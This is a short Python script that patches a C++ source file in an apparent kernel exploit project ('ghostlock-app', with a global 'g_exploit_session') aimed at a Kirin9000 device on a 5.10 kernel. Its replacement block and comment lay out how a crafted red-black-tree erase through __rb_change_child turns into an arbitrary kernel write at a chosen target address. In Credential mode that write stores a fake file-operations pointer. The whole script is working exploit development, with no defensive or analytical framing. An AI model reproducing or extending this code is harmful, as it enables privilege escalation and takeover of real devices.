p = (r'E:\Kirin9000-43499\ghostlock-app\src\core\route'
     r'\select_stack_route.cpp')
s = open(p, encoding='utf-8').read()

old = """            struct pselect_waiter_word words[] = {
                {2, (session::g_exploit_session.heap.current.fake_right), "tree_pc"},
                {3, 0, "tree_right"},
                {4, request->target, "tree_left"},
                {5, (session::g_exploit_session.heap.current.fake_right), "pi_pc"},
                {6, 0, "pi_right"},
                {7, request->target, "pi_left"},"""

new = """            /* NOP-AN00 (5.10) erase algebra. __rb_change_child() writes
             * parent->rb_right when parent->rb_left != old, so with
             * parent = target - 8 the store lands exactly at *target and the
             * value has to ride rb_left (the !child arm's tmp).  The upstream
             * 6.1 table put the value in rb_parent_color and the target in
             * rb_left, which is a no-op on this kernel: pc = 0 makes
             * change_child() write the lock's root instead. */
            const uint64_t write_pc =
                    static_cast<uint64_t>(request->target) - 8ULL;
            const uint64_t write_value =
                    request->mode == memory::WriteMode::Credential
                        ? static_cast<uint64_t>(session::g_exploit_session.heap.current.fake_fops)
                        : 0ULL;
            struct pselect_waiter_word words[] = {
                {2, write_pc, "tree_pc"},
                {3, 0, "tree_right"},
                {4, write_value, "tree_left"},
                {5, write_pc, "pi_pc"},
                {6, 0, "pi_right"},
                {7, write_value, "pi_left"},"""

assert old in s
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('select_stack_route.cpp: pc = target-8, value in rb_left')
